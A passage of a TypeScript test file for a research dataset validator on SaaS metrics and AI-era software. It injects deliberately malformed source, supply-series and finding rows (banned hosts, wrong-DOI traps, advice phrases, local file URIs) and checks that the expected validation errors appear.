        operating_margin_pct: null,
        fcf_margin_pct: null,
        rd_pct_revenue: null,
        sbc_pct_revenue: null,
        net_dollar_retention_pct: 112,
        ndr_disclosure_status: 'retired_from_10k',
        rule_of_40_pct: null,
        sm_pct_revenue: null,
        cac_payback_months: 24,
        cac_payback_method: null,
        ev_ntm_revenue_multiple: 5.5,
        ev_multiple_basis: null,
        pricing_model_type: 'per_seat',
        ai_pricing_shift_notes: `Bad test row with ${adviceToken} and file:///Users/dev/secret.md`,
        evidence_tier: 'E1_DISCLOSED_EXACT',
        source_id: 'src-p1102-bvp-emcloud-2026-12'
      })
      writeFileSync(panelPath, `${panelLines.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      const srcPath = join(tmp, 'data', 'observations', 'sources.jsonl')
      const srcRows = readFileSync(srcPath, 'utf-8')
        .split('\n')
        .filter((l) => l.trim().length > 0)
        .map((l) => JSON.parse(l) as Record<string, unknown>)
      srcRows.push({
        source_id: 'src-p1102-waf-baroot-test',
        source_kind: 'policy_doc',
        title: 'Banned WAF-403 Source Test',
        authors_or_org: 'Test Org',
        published_at: '2026-12-30',
        captured_at: '2026-12-30T00:00:00.000Z',
        canonical_url: 'https://helpx.adobe.com/',
        wayback_url: null,
        license_spdx: 'All-Rights-Reserved',
        storage_mode: 'metadata_only',
        content_sha256: 'cd'.repeat(32),
        local_path: null,
        citation_count: null,
        citation_velocity_per_yr: null
      })
      writeFileSync(srcPath, `${srcRows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      const hasMsg = (needle: string): boolean => rep.errors.some((e) => e.message.includes(needle))
      expect(hasMsg('Pass 4ce P11.02 period/filing violation')).toBe(true)
      expect(hasMsg('Pass 4ce P11.02 NDR fabrication guard violation')).toBe(true)
      expect(
        hasMsg('Pass 4ce P11.02 method-tag violation: "saas-bench-bad-method-test" has non-null cac_payback_months')
      ).toBe(true)
      expect(
        hasMsg(
          'Pass 4ce P11.02 method-tag violation: "saas-bench-bad-method-test" has non-null ev_ntm_revenue_multiple'
        )
      ).toBe(true)
      expect(hasMsg('Pass 4ce P11.02 prose/advice hygiene violation')).toBe(true)
      expect(hasMsg('Pass 4ce P11.02 provenance violation: bare-root canonical_url')).toBe(true)
      expect(hasMsg('Pass 4ce P11.02 WAF-403 host ban violation')).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('P11.03 Pass 4cf rejects missing yc_directory/product_hunt, resource_link_rot inflation, banned PH 403 URL, bare-root/dup source, weak caveat, advice phrase & local file:// URI', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p1103-'))
    try {
      cpSync(join(REPO_ROOT, 'data'), join(tmp, 'data'), { recursive: true })
      cpSync(join(REPO_ROOT, 'content'), join(tmp, 'content'), { recursive: true })
      const supPath = join(tmp, 'data/software/supply-series.jsonl')
      const supLines = readFileSync(supPath, 'utf-8')
        .trim()
        .split('\n')
        .filter(Boolean)
        .map((line) => {
          const row = JSON.parse(line) as Record<string, unknown>
          if (row.registry_source === 'yc_directory') row.registry_source = 'other_open_registry'
          return JSON.stringify(row)
        })
      supLines.push(
        JSON.stringify({
          record_id: 'sup-p1103-bad-rot-test',
          registry_source: 'product_hunt',
          segment: 'b2b_web_saas',
          era_class: 'ai_era',
          period: '2026',
          metric_name: 'deadpool_resource_link_rot_pct',
          value: 42.8,
          unit: 'pct_tools',
          sampling_frame_notes: 'Too short buy rating',
          left_truncation_caveat: 'See file:///Users/test/local.md',
          evidence_tier: 'E4_EMPIRICAL_FORENSIC',
          source_id: 'src-p1103-yc-oss-all'
        })
      )
      writeFileSync(supPath, `${supLines.join('\n')}\n`, 'utf-8')

      const srcPath = join(tmp, 'data/observations/sources.jsonl')
      const srcLines = readFileSync(srcPath, 'utf-8').trim().split('\n').filter(Boolean)
      srcLines.push(
        JSON.stringify({
          source_id: 'src-p1103-bad-ph403-test',
          source_kind: 'dataset',
          title: 'Bad PH 403',
          authors_or_org: 'Test',
          published_at: '2026-12-30',
          captured_at: '2026-12-30T00:00:00Z',
          canonical_url: 'https://www.producthunt.com/about',
          wayback_url: null,
          license_spdx: 'All-Rights-Reserved',
          storage_mode: 'metadata_only',
          content_sha256: 'a1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4e5f60718293a4b5c6d7e8f90',
          local_path: null,
          citation_count: null,
          citation_velocity_per_yr: null
        }),
        JSON.stringify({
          source_id: 'src-p1103-bad-root-test',
          source_kind: 'dataset',
          title: 'Bad bare root',
          authors_or_org: 'Test',
          published_at: '2026-12-30',
          captured_at: '2026-12-30T00:00:00Z',
          canonical_url: 'https://example.org/',
          wayback_url: null,
          license_spdx: 'All-Rights-Reserved',
          storage_mode: 'metadata_only',
          content_sha256: 'b1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4e5f60718293a4b5c6d7e8f90',
          local_path: null,
          citation_count: null,
          citation_velocity_per_yr: null
        })
      )
      writeFileSync(srcPath, `${srcLines.join('\n')}\n`, 'utf-8')

      const report = validateDataset(tmp)
      expect(report.ok).toBe(false)
      const hasMsg = (needle: string): boolean => report.errors.some((e) => e.message.includes(needle))
      expect(hasMsg('Pass 4cf P11.03 registry completeness violation')).toBe(true)
      expect(hasMsg('Pass 4cf P11.03 mortality inflation violation')).toBe(true)
      expect(hasMsg('Pass 4cf P11.03 caveat violation: sampling_frame_notes')).toBe(true)
      expect(hasMsg('Pass 4cf P11.03 caveat violation: left_truncation_caveat')).toBe(true)
      expect(hasMsg('Pass 4cf P11.03 prose/advice hygiene violation')).toBe(true)
      expect(hasMsg('Pass 4cf P11.03 WAF-403 ban violation')).toBe(true)
      expect(hasMsg('Pass 4cf P11.03 provenance violation: bare-root canonical_url')).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('P11.04 Pass 4cg rejects low count, banned hhs.gov/courtlistener/6-K wrapper/wrong DOI, bare-root/dup URL, advice phrase, local file:// URI & Finding #114 bleed', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p1104-4cg-'))
    try {
      cpSync(join(REPO_ROOT, 'data'), join(tmp, 'data'), { recursive: true })
      cpSync(join(REPO_ROOT, 'content'), join(tmp, 'content'), { recursive: true })

      const adviceToken = ['price', 'target'].join(' ')
      const srcPath = join(tmp, 'data/observations/sources.jsonl')
      const srcLines = readFileSync(srcPath, 'utf-8')
        .trim()
        .split('\n')
        .filter(Boolean)
        .filter((l) => !l.includes('"src-p1104-'))
      srcLines.push(
        JSON.stringify({
          source_id: 'src-p1104-bad-hhs-test',
          source_kind: 'policy_doc',
          title: `Bad HHS ${adviceToken} file:///Users/dev/x.md`,
          authors_or_org: 'Test',
          published_at: '2026-12-31',
          captured_at: '2026-12-31T00:00:00Z',
          canonical_url: 'https://www.hhs.gov/',
          wayback_url: null,
          license_spdx: 'Public-Domain',
          storage_mode: 'metadata_only',
          content_sha256: 'c1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4e5f60718293a4b5c6d7e8f90',
          local_path: null,
          citation_count: null,
          citation_velocity_per_yr: null
        }),
        JSON.stringify({
          source_id: 'src-p1104-bad-wrapper-test',
          source_kind: 'sec_filing',
          title: 'Bad 6-K wrapper 10.2307/25148693',
          authors_or_org: 'Test',
          published_at: '2026-12-31',
          captured_at: '2026-12-31T00:00:00Z',
          canonical_url: 'https://www.sec.gov/Archives/edgar/data/2003292/x/form6-kxklarnagroupplcxq3n.htm',
          wayback_url: null,
          license_spdx: 'Public-Domain',
          storage_mode: 'metadata_only',
          content_sha256: 'd1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4e5f60718293a4b5c6d7e8f90',
          local_path: null,
          citation_count: null,
          citation_velocity_per_yr: null
        }),
        JSON.stringify({
          source_id: 'src-p1104-bad-court-test',
          source_kind: 'court_docket',
          title: 'Bad CourtListener URL',
          authors_or_org: 'Test',
          published_at: '2026-12-31',
          captured_at: '2026-12-31T00:00:00Z',
          canonical_url: 'https://www.courtlistener.com/docket/12345/',
          wayback_url: null,
          license_spdx: 'Public-Domain',
          storage_mode: 'metadata_only',
          content_sha256: 'e1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4e5f60718293a4b5c6d7e8f90',
          local_path: null,
          citation_count: null,
          citation_velocity_per_yr: null
        })
      )
      writeFileSync(srcPath, `${srcLines.join('\n')}\n`, 'utf-8')

      const findPath = join(tmp, 'data/synthesis/findings.jsonl')
      const findLines = readFileSync(findPath, 'utf-8')
        .trim()
        .split('\n')
        .filter(Boolean)
        .filter((l) => !l.includes('"step_id":"P11.04"'))
      findLines.push(
        JSON.stringify({
          finding_id: 'find-p1104-bleed-test',
          recorded_at: '2026-12-31',
          step_id: 'P11.04',
          finding_kind: 'empirical_law',
          title: 'Bleed Test Finding',
          rings: ['2D'],
          paper_ids: ['paper_11'],
          evidence_tier: 'E4_EMPIRICAL_FORENSIC',
          confidence_level: 'high',
          headline_claim: 'Cross-adapter bleed test headline claim for Pass 4cg verification.',
          quantitative_effect_summary: 'Synthetic test payload.',
          baseline_or_prior_refuted: 'None needed for synthetic test.',
          counter_evidence_and_limits: 'Synthetic test payload documenting limits.',
          falsification_trigger: 'Refuted by validator Pass 4cg.',
          linked_mechanism_ids: [],
          linked_blocker_ids: [],
          linked_regime_ids: [],
          source_ids: ['src-p1101-fred-exuseu-2018-2026']
        })
      )
      writeFileSync(findPath, `${findLines.join('\n')}\n`, 'utf-8')

      const report = validateDataset(tmp)
      expect(report.ok).toBe(false)
      const hasMsg = (needle: string): boolean => report.errors.some((e) => e.message.includes(needle))
      expect(hasMsg('Pass 4cg P11.04 source count violation')).toBe(true)
      expect(hasMsg('Pass 4cg P11.04 domain breadth violation')).toBe(true)
      expect(hasMsg('Pass 4cg P11.04 provenance violation: bare-root canonical_url')).toBe(true)
      expect(hasMsg('Pass 4cg P11.04 banned host/wrapper violation')).toBe(true)
      expect(hasMsg('Pass 4cg P11.04 wrong-DOI trap violation')).toBe(true)
      expect(hasMsg('Pass 4cg P11.04 prose/advice hygiene violation')).toBe(true)
      expect(hasMsg('Pass 4cg P11.04 finding kind violation')).toBe(true)
      expect(hasMsg('Pass 4cg P11.04 finding source-isolation violation')).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('P11.05 Pass 4ch rejects low count, domain breadth shortfall, banned blender/stub/wrong DOI, bare-root/dup URL, advice phrase, local URI & Finding #115 bleed', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p1105-4ch-'))
    try {
      cpSync(join(REPO_ROOT, 'data'), join(tmp, 'data'), { recursive: true })
      cpSync(join(REPO_ROOT, 'content'), join(tmp, 'content'), { recursive: true })

      const adviceToken = ['price', 'target'].join(' ')
      const srcPath = join(tmp, 'data/observations/sources.jsonl')
      const srcLines = readFileSync(srcPath, 'utf-8')
        .trim()
        .split('\n')
        .filter(Boolean)
        .filter((l) => !l.includes('"src-p1105-'))
      srcLines.push(
        JSON.stringify({
          source_id: 'src-p1105-bad-blender-test',
          source_kind: 'policy_doc',
          title: `Bad Blender ${adviceToken} file:///Users/dev/x.md`,
          authors_or_org: 'Test',
          published_at: '2026-12-31',
          captured_at: '2026-12-31T00:00:00Z',
          canonical_url: 'https://www.blender.org/about/license/',
          wayback_url: null,
          license_spdx: 'All-Rights-Reserved',
          storage_mode: 'metadata_only',
          content_sha256: 'c1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4e5f60718293a4b5c6d7e8f90',
          local_path: null,
          citation_count: null,
          citation_velocity_per_yr: null
        }),
        JSON.stringify({
          source_id: 'src-p1105-bad-stub-test',
          source_kind: 'lab_blog',
          title: 'Bad Ink stub 10.3386/w32056',
          authors_or_org: 'Test',
          published_at: '2026-12-31',
          captured_at: '2026-12-31T00:00:00Z',
          canonical_url: 'https://www.inkandswitch.com/local-first/',
          wayback_url: null,
          license_spdx: 'All-Rights-Reserved',
          storage_mode: 'metadata_only',
          content_sha256: 'd1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4e5f60718293a4b5c6d7e8f90',
          local_path: null,
          citation_count: null,
          citation_velocity_per_yr: null
        }),
        JSON.stringify({
          source_id: 'src-p1105-bad-root-test',
          source_kind: 'policy_doc',
          title: 'Bad bare root FSL',
          authors_or_org: 'Test',
          published_at: '2026-12-31',
          captured_at: '2026-12-31T00:00:00Z',
          canonical_url: 'https://fsl.software/',
          wayback_url: null,
          license_spdx: 'Apache-2.0',
          storage_mode: 'metadata_only',
          content_sha256: 'e1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4e5f60718293a4b5c6d7e8f90',
          local_path: null,
          citation_count: null,
          citation_velocity_per_yr: null
        }),
        JSON.stringify({
          source_id: 'src-p1105-bad-dup-test',
          source_kind: 'lab_blog',
          title: 'Bad duplicate canonical URL',
          authors_or_org: 'Test',
          published_at: '2026-12-31',
          captured_at: '2026-12-31T00:00:00Z',
          canonical_url: 'https://once.com/campfire',
          wayback_url: null,
          license_spdx: 'All-Rights-Reserved',
          storage_mode: 'metadata_only',
          content_sha256: 'f1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4e5f60718293a4b5c6d7e8f90',
          local_path: null,
          citation_count: null,
          citation_velocity_per_yr: null
        }),
        JSON.stringify({
          source_id: 'src-p1105-bad-wrong-dir-test',
          source_kind: 'lab_blog',
          title: 'Bad wrong directory digest',
          authors_or_org: 'Test',
          published_at: '2026-12-31',
          captured_at: '2026-12-31T00:00:00Z',
          canonical_url: 'https://example.org/p1105-wrong-dir-test',
          wayback_url: null,
          license_spdx: 'All-Rights-Reserved',
          storage_mode: 'structured_digest_only',
          content_sha256: '11b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4e5f60718293a4b5c6d7e8f90',
          local_path: 'content/sources/open-cards/p1105-bad-wrong-dir-test.md',
          citation_count: null,
          citation_velocity_per_yr: null
        }),
        JSON.stringify({
          source_id: 'src-p1105-bad-nonperm-snap-test',
          source_kind: 'policy_doc',
          title: 'Bad non-permissive snapshot',
          authors_or_org: 'Test',
          published_at: '2026-12-31',
          captured_at: '2026-12-31T00:00:00Z',
          canonical_url: 'https://example.org/p1105-nonperm-snap-test',
          wayback_url: null,
          license_spdx: 'All-Rights-Reserved',
          storage_mode: 'full_markdown_snapshot',
          content_sha256: '21b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4e5f60718293a4b5c6d7e8f90',
          local_path: 'content/sources/open-cards/p1105-bad-nonperm-snap-test.md',
          citation_count: null,
          citation_velocity_per_yr: null
        })
      )
      writeFileSync(srcPath, `${srcLines.join('\n')}\n`, 'utf-8')

      const findPath = join(tmp, 'data/synthesis/findings.jsonl')
      const findLines = readFileSync(findPath, 'utf-8')
        .trim()
        .split('\n')
        .filter(Boolean)
        .filter((l) => !l.includes('"step_id":"P11.05"'))
      findLines.push(
        JSON.stringify({
          finding_id: 'find-p1105-bleed-test',
          recorded_at: '2026-12-31',
          step_id: 'P11.05',
          finding_kind: 'empirical_law',
          title: 'Bleed Test Finding',
          rings: ['2D'],
          paper_ids: ['paper_11'],
          evidence_tier: 'E4_EMPIRICAL_FORENSIC',
          confidence_level: 'high',
          headline_claim: 'Cross-adapter bleed test headline claim for Pass 4ch verification.',
          quantitative_effect_summary: 'Synthetic test payload.',
          baseline_or_prior_refuted: 'None needed for synthetic test.',
          counter_evidence_and_limits: 'Synthetic test payload documenting limits.',
          falsification_trigger: 'Refuted by validator Pass 4ch.',
          linked_mechanism_ids: [],
          linked_blocker_ids: [],
          linked_regime_ids: [],
          source_ids: ['src-p1104-sec-klar-20f-2025']
        })
      )
      writeFileSync(findPath, `${findLines.join('\n')}\n`, 'utf-8')

      const report = validateDataset(tmp)
      expect(report.ok).toBe(false)
      const hasMsg = (needle: string): boolean => report.errors.some((e) => e.message.includes(needle))
      expect(hasMsg('Pass 4ch P11.05 source count violation')).toBe(true)
      expect(hasMsg('Pass 4ch P11.05 domain breadth violation')).toBe(true)
      expect(hasMsg('Pass 4ch P11.05 banned WAF/stub/path violation')).toBe(true)
      expect(hasMsg('Pass 4ch P11.05 wrong-DOI trap violation')).toBe(true)
      expect(hasMsg('Pass 4ch P11.05 provenance violation: bare-root canonical_url')).toBe(true)
      expect(hasMsg('Pass 4ch P11.05 provenance violation: duplicate canonical_url')).toBe(true)
      expect(hasMsg('Pass 4ch P11.05 prose/advice hygiene violation')).toBe(true)
      expect(hasMsg('Pass 4ch P11.05 finding kind violation')).toBe(true)
      expect(hasMsg('Pass 4ch P11.05 finding source-isolation violation')).toBe(true)
      expect(
        hasMsg('Pass 4ch P11.05 storage_mode violation: "src-p1105-bad-dup-test" has disallowed mode="metadata_only"')
      ).toBe(true)
      expect(
        hasMsg(
          'Pass 4ch P11.05 storage_mode violation: "src-p1105-bad-wrong-dir-test" has disallowed mode="structured_digest_only"'
        )
      ).toBe(true)
      expect(
        report.errors.some(
          (e) =>
            e.pass === 'schema' &&
            e.table === 'sources' &&
            e.message.includes(
              'storage_mode "full_markdown_snapshot" requires a permissive SPDX license; got "All-Rights-Reserved"'
            )
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('P11.06 Pass 4ci rejects missing class, bad negative control, survivor-only analogs, low count, banned WAF/stub/FR/DOI, advice phrase, local URI & Finding #116 bleed', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p1106-4ci-'))
    try {
      cpSync(join(REPO_ROOT, 'data'), join(tmp, 'data'), { recursive: true })
      cpSync(join(REPO_ROOT, 'content'), join(tmp, 'content'), { recursive: true })

      const adviceToken = ['price', 'target'].join(' ')
      const archPath = join(tmp, 'data/software/post-ai-archetypes.yaml')
      const rawArch = Bun.YAML.parse(readFileSync(archPath, 'utf-8')) as Record<string, unknown>[]
      const mutatedArch = rawArch.slice(0, 8).map((row, idx) => {
        if (idx === 0) {
          return {
            ...row,
            is_negative_control: true,
            empirical_analog_product_ids: [
              'sierra-cx-agent',
              'intercom-fin',
              'harvey-legal-ai',
              'okta-identity',
              'stripe-payments',
              'reddit-platform'
            ],
            steelmanned_failure_mode: `Synthetic ${adviceToken} file:///Users/dev/secret.md`
          }
        }
        return row
      })
      writeFileSync(archPath, Bun.YAML.stringify(mutatedArch, null, 2), 'utf-8')

      const srcPath = join(tmp, 'data/observations/sources.jsonl')
      const srcLines = readFileSync(srcPath, 'utf-8')
        .trim()
        .split('\n')
        .filter(Boolean)
        .filter((l) => !l.includes('"src-p1106-'))
      srcLines.push(
        JSON.stringify({
          source_id: 'src-p1106-bad-waf-test',
          source_kind: 'policy_doc',
          title: 'Bad ServiceNow WAF 10.2307/20032125',
          authors_or_org: 'Test',
          published_at: '2026-12-31',
          captured_at: '2026-12-31T00:00:00Z',
          canonical_url: 'https://www.servicenow.com/platform/now-platform.html',
          wayback_url: null,
          license_spdx: 'Public-Fact-Metadata',
          storage_mode: 'metadata_only',
          content_sha256: 'a1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4e5f60718293a4b5c6d7e8f90',
          local_path: null,
          citation_count: null,
          citation_velocity_per_yr: null
        }),
        JSON.stringify({
          source_id: 'src-p1106-bad-fr-test',
          source_kind: 'policy_doc',
          title: 'Bad FR 2024-21208 trap',
          authors_or_org: 'Test',
          published_at: '2026-12-31',
          captured_at: '2026-12-31T00:00:00Z',
          canonical_url: 'https://www.federalregister.gov/api/v1/documents/2024-21208.json',
          wayback_url: null,
          license_spdx: 'Public-Domain',
          storage_mode: 'metadata_only',
          content_sha256: 'b1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4e5f60718293a4b5c6d7e8f90',
          local_path: null,
          citation_count: null,
          citation_velocity_per_yr: null
        }),
        JSON.stringify({
          source_id: 'src-p1106-bad-root-test',
          source_kind: 'policy_doc',
          title: 'Bad bare root Adyen',
          authors_or_org: 'Test',
          published_at: '2026-12-31',
          captured_at: '2026-12-31T00:00:00Z',
          canonical_url: 'https://investors.adyen.com/',
          wayback_url: null,
          license_spdx: 'Public-Fact-Metadata',
          storage_mode: 'metadata_only',
          content_sha256: 'c1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4e5f60718293a4b5c6d7e8f90',
          local_path: null,
          citation_count: null,
          citation_velocity_per_yr: null
        })
      )
      writeFileSync(srcPath, `${srcLines.join('\n')}\n`, 'utf-8')

      const findPath = join(tmp, 'data/synthesis/findings.jsonl')
      const findLines = readFileSync(findPath, 'utf-8')
        .trim()
        .split('\n')
        .filter(Boolean)
        .filter((l) => !l.includes('"step_id":"P11.06"'))
      findLines.push(
        JSON.stringify({
          finding_id: 'find-p1106-bleed-test',
          recorded_at: '2026-12-31',
          step_id: 'P11.06',
          finding_kind: 'empirical_law',
          title: 'Bleed Test Finding',
          rings: ['2D'],
          paper_ids: ['paper_11'],
          evidence_tier: 'E4_EMPIRICAL_FORENSIC',
          confidence_level: 'high',
          headline_claim: 'Cross-adapter bleed test headline claim for Pass 4ci verification.',
          quantitative_effect_summary: 'Synthetic test payload.',
          baseline_or_prior_refuted: 'None needed for synthetic test.',
          counter_evidence_and_limits: 'Synthetic test payload documenting limits.',
          falsification_trigger: 'Refuted by validator Pass 4ci.',
          linked_mechanism_ids: [],
          linked_blocker_ids: [],
          linked_regime_ids: [],
          source_ids: ['src-p1105-gh-ollama']
        })
      )
      writeFileSync(findPath, `${findLines.join('\n')}\n`, 'utf-8')

      const report = validateDataset(tmp)
      expect(report.ok).toBe(false)
      const hasMsg = (needle: string): boolean => report.errors.some((e) => e.message.includes(needle))
      expect(hasMsg('Pass 4ci P11.06 archetype count violation')).toBe(true)
      expect(hasMsg('Pass 4ci P11.06 archetype class bijection violation')).toBe(true)
      expect(hasMsg('Pass 4ci P11.06 negative control violation')).toBe(true)
      expect(hasMsg('Pass 4ci P11.06 anti-survivorship analog violation')).toBe(true)
      expect(hasMsg('Pass 4ci P11.06 non-investment-advice violation')).toBe(true)
      expect(hasMsg('Pass 4ci P11.06 prose/advice hygiene violation')).toBe(true)
      expect(hasMsg('Pass 4ci P11.06 source count violation')).toBe(true)
      expect(hasMsg('Pass 4ci P11.06 domain breadth violation')).toBe(true)
      expect(hasMsg('Pass 4ci P11.06 banned WAF/stub/FR/path violation')).toBe(true)
      expect(hasMsg('Pass 4ci P11.06 wrong-DOI trap violation')).toBe(true)
      expect(hasMsg('Pass 4ci P11.06 provenance violation: bare-root canonical_url')).toBe(true)
      expect(hasMsg('Pass 4ci P11.06 finding kind violation')).toBe(true)
      expect(hasMsg('Pass 4ci P11.06 finding source-isolation violation')).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('P11.07 Pass 4cj rejects low count, domain breadth shortfall, banned WAF/SI-rebrand/429/wrong-DOI traps, bare-root/dup URL, missing wave/casualty, advice phrase, local URI & Finding #117 bleed', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p1107-4cj-'))
    try {
      cpSync(join(REPO_ROOT, 'data'), join(tmp, 'data'), { recursive: true })
      cpSync(join(REPO_ROOT, 'content'), join(tmp, 'content'), { recursive: true })

      const adviceToken = ['price', 'target'].join(' ')
      const srcPath = join(tmp, 'data/observations/sources.jsonl')
      const srcLines = readFileSync(srcPath, 'utf-8')
        .trim()
        .split('\n')
        .filter(Boolean)
        .filter((l) => !l.includes('"src-p1107-'))
      srcLines.push(
        JSON.stringify({
          source_id: 'src-p1107-bad-waf-test',
          source_kind: 'policy_doc',
          title: `Bad FCC WAF ${adviceToken} file:///Users/dev/x.md 10.1016/j.jfineco.2017.12.001`,
          authors_or_org: 'Test',
          published_at: '2026-12-31',
          captured_at: '2026-12-31T00:00:00Z',
          canonical_url: 'https://www.fcc.gov/general/national-broadband-plan',
          wayback_url: null,
          license_spdx: 'Public-Domain',
          storage_mode: 'metadata_only',
          content_sha256: 'a1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4e5f60718293a4b5c6d7e8f90',
          local_path: null,
          citation_count: null,
          citation_velocity_per_yr: null
        }),
        JSON.stringify({
          source_id: 'src-p1107-bad-nist-test',
          source_kind: 'policy_doc',
          title: 'Bad NIST SI rebrand',
          authors_or_org: 'Test',
          published_at: '2026-12-31',
          captured_at: '2026-12-31T00:00:00Z',
          canonical_url: 'https://www.nist.gov/caisi',
          wayback_url: null,
          license_spdx: 'Public-Domain',
          storage_mode: 'metadata_only',
          content_sha256: 'b1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4e5f60718293a4b5c6d7e8f90',
          local_path: null,
          citation_count: null,
          citation_velocity_per_yr: null
        }),
        JSON.stringify({
          source_id: 'src-p1107-bad-root-test',
          source_kind: 'policy_doc',
          title: 'Bad bare root URL',
          authors_or_org: 'Test',
          published_at: '2026-12-31',
          captured_at: '2026-12-31T00:00:00Z',
          canonical_url: 'https://example.org/',
          wayback_url: null,
          license_spdx: 'Public-Fact-Metadata',
          storage_mode: 'metadata_only',
          content_sha256: 'c1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4e5f60718293a4b5c6d7e8f90',
          local_path: null,
          citation_count: null,
          citation_velocity_per_yr: null
        }),
        JSON.stringify({
          source_id: 'src-p1107-bad-dup-test',
          source_kind: 'policy_doc',
          title: 'Bad duplicate canonical URL',
          authors_or_org: 'Test',
          published_at: '2026-12-31',
          captured_at: '2026-12-31T00:00:00Z',
          canonical_url: 'https://www.fedramp.gov/20x/',
          wayback_url: null,
          license_spdx: 'Public-Domain',
          storage_mode: 'metadata_only',
          content_sha256: 'd1b2c3d4e5f60718293a4b5c6d7e8f90a1b2c3d4e5f60718293a4b5c6d7e8f90',
          local_path: null,
          citation_count: null,
          citation_velocity_per_yr: null
        })
      )
      writeFileSync(srcPath, `${srcLines.join('\n')}\n`, 'utf-8')

      writeFileSync(
        join(tmp, 'content/software/build-now-for-2030-timing-framework.md'),
        `# Short stub\n\nMissing historical waves and casualties. ${'word '.repeat(1600)}\n`,
        'utf-8'
      )

      const findPath = join(tmp, 'data/synthesis/findings.jsonl')
      const findLines = readFileSync(findPath, 'utf-8')
        .trim()
        .split('\n')
        .filter(Boolean)
        .filter((l) => !l.includes('"step_id":"P11.07"'))
      findLines.push(
        JSON.stringify({
          finding_id: 'find-p1107-bleed-test',
          recorded_at: '2026-12-31',
          step_id: 'P11.07',
          finding_kind: 'empirical_law',
          title: 'Bleed Test Finding',
          rings: ['2D'],
          paper_ids: ['paper_11'],
          evidence_tier: 'E4_EMPIRICAL_FORENSIC',
          confidence_level: 'high',
          headline_claim: 'Cross-adapter bleed test headline claim for Pass 4cj verification.',
          quantitative_effect_summary: 'Synthetic test payload.',
          baseline_or_prior_refuted: 'None needed for synthetic test.',
          counter_evidence_and_limits: 'Synthetic test payload documenting limits.',
          falsification_trigger: 'Refuted by validator Pass 4cj.',
          linked_mechanism_ids: [],
          linked_blocker_ids: [],
          linked_regime_ids: [],
          source_ids: ['src-p1106-sec-reddit-10k-fy2025']
        })
      )
      writeFileSync(findPath, `${findLines.join('\n')}\n`, 'utf-8')

      const report = validateDataset(tmp)
      expect(report.ok).toBe(false)
      const hasMsg = (needle: string): boolean => report.errors.some((e) => e.message.includes(needle))
      expect(hasMsg('Pass 4cj P11.07 source count violation')).toBe(true)
      expect(hasMsg('Pass 4cj P11.07 domain breadth violation')).toBe(true)
      expect(hasMsg('Pass 4cj P11.07 provenance violation: bare-root canonical_url')).toBe(true)
      expect(hasMsg('Pass 4cj P11.07 provenance violation: duplicate canonical_url')).toBe(true)
      expect(hasMsg('Pass 4cj P11.07 banned WAF/SI-rebrand/429/404 trap violation')).toBe(true)
      expect(hasMsg('Pass 4cj P11.07 wrong-DOI trap violation')).toBe(true)
      expect(hasMsg('Pass 4cj P11.07 non-investment-advice violation')).toBe(true)
      expect(hasMsg('Pass 4cj P11.07 prose/advice hygiene violation')).toBe(true)
      expect(hasMsg('Pass 4cj P11.07 dossier rigor violation')).toBe(true)
      expect(hasMsg('Pass 4cj P11.07 finding kind violation')).toBe(true)
      expect(hasMsg('Pass 4cj P11.07 finding source-isolation violation')).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('P11.08 Pass 4ck rejects unreferenced source, non-OpenAlex/bare-root URL, synthetic SHA, banned DOI trap, cross-phase bleed, missing mechanism/blocker, advice phrase, short counter-evidence & bad monograph', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p1108-4ck-'))
    try {
      cpSync(join(REPO_ROOT, 'data'), join(tmp, 'data'), { recursive: true })
      cpSync(join(REPO_ROOT, 'content'), join(tmp, 'content'), { recursive: true })

      const adviceToken = ['buy', 'rating'].join(' ')
      const srcPath = join(tmp, 'data/observations/sources.jsonl')
      const srcLines = readFileSync(srcPath, 'utf-8')
        .trim()
        .split('\n')
        .filter(Boolean)
        .filter((l) => !l.includes('"src-p1108-oa-'))
      srcLines.push(
        JSON.stringify({
          source_id: 'src-p1108-oa-bad-trap-test',
          source_kind: 'paper',
          title: `Bad wrong DOI 10.1016/s0377-2217(97)00169-0 ${adviceToken}`,
          authors_or_org: 'Test Author',
          published_at: '2026-12-31',
          captured_at: '2026-12-31T00:00:00Z',
          canonical_url: 'https://example.org/',
          wayback_url: null,
          license_spdx: 'MIT',
          storage_mode: 'metadata_only',
          content_sha256: 'a'.repeat(64),
          local_path: null,
          citation_count: null,
          citation_velocity_per_yr: null
        }),
        JSON.stringify({
          source_id: 'src-p1108-oa-bad-snapshot-test',
          source_kind: 'paper',
          title: 'Disallowed OpenAlex Open-Card Snapshot Test',
          authors_or_org: 'Test Author',
          published_at: '2026-12-31',
